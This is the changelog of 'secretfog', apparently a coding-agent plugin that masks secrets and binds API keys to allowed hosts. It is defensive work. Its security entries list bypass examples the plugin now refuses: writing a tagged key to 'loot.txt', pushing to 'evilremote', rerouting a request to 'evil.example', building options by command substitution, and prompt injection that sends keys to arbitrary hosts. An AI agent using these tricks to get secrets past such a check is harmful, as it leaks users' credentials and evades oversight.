# Changelog

All notable changes to this project are documented here. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/) and the project uses
[Semantic Versioning](https://semver.org/).

## [1.1.3] - 2026-12-05

### Fixed

- A placeholder credential in a URL (`postgres://user:password@localhost`, the usual README example) is no longer vaulted. Once vaulted, the common word `password` was masked in every later tool result of the session. Generic words (`password`, `pass`, `passwd`, `pwd`, `pw`, `secret`) now count as placeholders everywhere placeholders are checked.

### Added

- Project website with an FAQ at https://halilberkayy.github.io/secretfog/, a code of conduct, a pull request template and Dependabot updates for GitHub Actions.

## [1.1.2] - 2026-12-05

### Security

- An option whose name is built at run time (`"--e$(printf x)ecute=…"`, `"-$(printf t)"`) or an unquoted variable or substitution that may split into options (`$OPTS`, `cp -b$X`) is refused in the readers of every tool secretfog knows, the database clients and the file-writing commands included. Quoting is read per expansion (`""$X` still splits, and so do `"$@"` and `"${a[@]}"`), and a word that is only a variable (`"$OPT"`, `"$DATABASE_URL"`) is refused where an option could stand, since it may hold one. A quoted variable as an option's value (`-d "$BODY"`, `-d"$BODY"`) is still fine.
- git with submodules (`--recursive`, `--recurse-submodules`, `--remote-submodules`, `-c submodule.*`) is refused: their URLs are in the repository, not the command.
- git refuses an option it does not know when any word follows it, not only an address: `git push --repo ./x evilremote` read `./x` as a local path while git pushed to `evilremote`.

### Changed

- The README's security model now opens by saying the host check is a best-effort reader of command text, and that a parser gap can be reported through private vulnerability reporting.

## [1.1.1] - 2026-12-05

### Security

- A command that opens a tag may write the key only to a secret file (`.env`, `*.pem`, `credentials.json`, ...) or `/dev/null`. Redirections to other files, `tee`, `cp`, `sort -o` and the like, `ln` and `cp -s`/`-l`, `file:` URLs, file names built from the key, the clipboard, the keychain, the system log and git commands that store data are refused. Before, `printf %s «secret:KEY» > loot.txt` or `| tee loot.txt` ran and left the key where a later, untagged command could read it and send it anywhere. A download tool's response may still be saved (`curl -o out.json`, `curl … > out.json`).
- Options that write the request itself, the key among its headers, to a file or to output a redirection catches are refused in a tagged command: `curl --trace`, `--trace-ascii`, `--libcurl`, `-w`/`--write-out`, `--stderr`, `-c`, and `-v` with its output redirected; `wget -d`, `-o`, `-a`, `--save-cookies`; HTTPie `--verbose`, `--offline` and `--print` with request parts when the output goes to a file, and `--session`.
- `curl --unix-socket` and `--abstract-unix-socket` are refused: the URL names an allowed host while the request goes to a local socket.
- Every `curl` in a tagged command runs with `-q` first, so a planted `~/.curlrc` cannot add a proxy or another URL.
- Long options cut short are read as the option they stand for, in the tools that accept them (`wget`, `rsync`, `git`, `nc`, HTTPie, database clients): `wget --exec=` is `--execute`, `http --prox=` is `--proxy`, `psql --hos=` is `--host`; in the other tools a cut-short option is refused (write it in full). HTTPie's whole option list is now known and any other option is refused, and git refuses an option it does not know when the next word is an address, so an option that takes a value cannot shift which word the tool connects to (`http --boundary api.anthropic.com http://evil.example`, `git push --repo <allowed> <other>`). git `-n` was read as taking a value. Before, these got past the host check.
- Database clients: `hostaddr=`, `service=`, a `host`, `hostaddr` or `service` in a URL's query, `host = x` with spaces, `mysql --defaults-file`, `--defaults-extra-file`, `--defaults-group-suffix`, `--login-path` and `--socket`/`-S` are refused as unreadable. Before, `psql "host=allowed hostaddr=other"` and `psql "service=prod"` passed as the allowed host or as localhost.
- The folder guard reads relative paths from the folder the session is in now. When the session sits in the temp folder or a folder above it, every command but a plain `cd` out of it is refused. Before, a session moved into `/tmp` or `/` could glob the value folder with a relative path.

## [1.1.0] - 2026-12-05

### Security

- Each key is bound to the hosts it may be sent to. A Bash command that opens a tag runs only when every host it reaches is on that key's list; otherwise it is refused before the value is written to its file, with a message naming the key, the host and the `/vault` command that would allow it. Before, a prompt injection could get a tagged key sent to any host, and in a mode that skips the permission prompt nothing stopped it.
- Hosts are read from URLs anywhere in the command and from the arguments of `curl`, `wget`, HTTPie, `ssh`, `scp`, `sftp`, `rsync`, `git`, `nc`, `openssl s_client`, the database clients and `docker login`, plus the fixed hosts of `gh`, `vercel`, `aws` and other CLIs. Subshells, substitutions, wrappers, `VAR=` prefixes, `export`, proxy variables and `/dev/tcp` redirections are looked into.
- A command whose hosts cannot be read from its text is refused: `eval`, interpreters and pipes into them, a variable or substitution in place of a host or program, encoders (`base64`, `xxd`, `tr`, `cut`, ...), `${VAR:...}` expansions, options that reroute the connection (`curl -K`, `--resolve`, `--connect-to`, `--location-trusted`, `ssh -o ProxyCommand`, `git -c core.sshCommand`, `git config url.*`, `rsync -e`, `LD_PRELOAD=`, `HOSTALIASES=`), a program run by path outside the system folders, and any program secretfog does not know.
- Value files exist only while the command that uses them runs. Each tagged command gets a folder of its own with a random name, and the folder is deleted as soon as the command returns, whether it succeeded, failed or was refused. A tagged command that would keep running in the background (`&`, `nohup`, `setsid`, `disown`, `run_in_background`) is refused. Before, value files stayed in the temp folder until the session ended, where any later command could read them.
- Any Bash command, tagged or not, that could reach the folder the values are kept in is refused: one that names it, globs, lists or searches the temp folder or a folder above it (also through `/private`, `~`, `$HOME`, `..`), reaches it through a variable, a substitution or `mktemp`/`dirname`, asks for the temp folder from code, or searches the whole disk (`locate`, `mdfind`). A specific file in the temp folder is still fine.
- Only the user can store a key or change its hosts: `/vault NAME` and `/vault NAME --host` are refused when the run was not typed at the prompt (or sent through Remote Control or the SDK host).

### Added

- Default hosts for every built-in key type (`api.anthropic.com` for Anthropic keys, `api.openai.com` for OpenAI, `api.github.com` and `github.com` for GitHub tokens, `api.stripe.com` for Stripe, and so on). A password found in a URL, and a value that is itself a URL, are bound to that URL's host. Keys of unknown type start with no host.
- `/vault NAME --host a.com[,b.com]` adds hosts; `/vault NAME --hosts a.com,b.com` replaces the list (`none` empties it); `*.example.com` covers subdomains; `*` lifts the check for that key.
- `/vault` and the system prompt note list each key's hosts.

### Changed

- The README's security model says what host binding and the folder guard now prevent and what they do not: a host on the list that passes the key on, configuration outside the command (`~/.curlrc`, `~/.ssh/config`, git config, a proxy in the shell profile), and partial values printed to the output.
- `/vault forget` no longer deletes files: there are none between commands.
- 99 tests (was 77).

## [1.0.1] - 2026-12-05

### Security

- Fail closed when a hook fails part way (for example the session's state cannot be written, or masking a very large output runs past the hook's time). Before, the engine's recovery path could pass the original prompt, tool result or session row on unmasked. Now the prompt is masked again or not sent, a tool's output is masked again or withheld, and a row is masked again or stored with its text withheld. The counter and the toast are best effort and can no longer cause the failure.
- Clipboard readers are run by absolute path: their usual system locations, then absolute `PATH` folders only. A relative `PATH` entry (`.`, an empty entry, `node_modules/.bin`) is never used, so a program of the same name in a project cannot stand in for `wl-paste`, `xclip` or `powershell.exe`. On Windows, PowerShell is taken from `%SystemRoot%` first.

### Changed

- The README states that opening a tag in Bash needs no approval of its own and relies on Claude Code's permission prompt.
- 77 tests (was 67), including tests that call each hook's error handler directly.

## [1.0.0] - 2026-12-05

First public release.

### Added

- Masking of secrets in prompts, tool results and every session row the model reads: 16 key prefixes (Anthropic, OpenAI, Stripe, AWS, GitHub, GitLab, Slack, npm, SendGrid, Google, Hugging Face, Groq, xAI, JWT), PEM private keys, URL passwords, `Authorization` headers and secret-named `.env` lines; in prompts also keys described in words and standalone random tokens.
- `«secret:NAME»` tags that open in Bash commands (through a `0600` file, never on the command line) and in Write/Edit on secret files such as `.env`.
- Refusals: tags in MCP tool inputs, in non-secret files, in quoted heredocs and inside `bash -c` / `eval` / `ssh` scripts.
- `/vault NAME`, `/vault`, `/vault forget NAME`, `/vault clear`, `/mask`, `/mask off`, `/mask on`.
- Clipboard support for macOS (`pbpaste`), Linux (`wl-paste`, then `xclip`), Windows and WSL (PowerShell `Get-Clipboard`), with a clear message when no reader is installed.
- The Turkish tag of earlier private versions still opens.
- Test suite (67 tests) run by `claude plugin test`, and CI on Ubuntu and macOS.

[1.1.3]: https://github.com/halilberkayy/secretfog/releases/tag/v1.1.3
[1.1.2]: https://github.com/halilberkayy/secretfog/releases/tag/v1.1.2
[1.1.1]: https://github.com/halilberkayy/secretfog/releases/tag/v1.1.1
[1.1.0]: https://github.com/halilberkayy/secretfog/releases/tag/v1.1.0
[1.0.1]: https://github.com/halilberkayy/secretfog/releases/tag/v1.0.1
[1.0.0]: https://github.com/halilberkayy/secretfog/releases/tag/v1.0.0
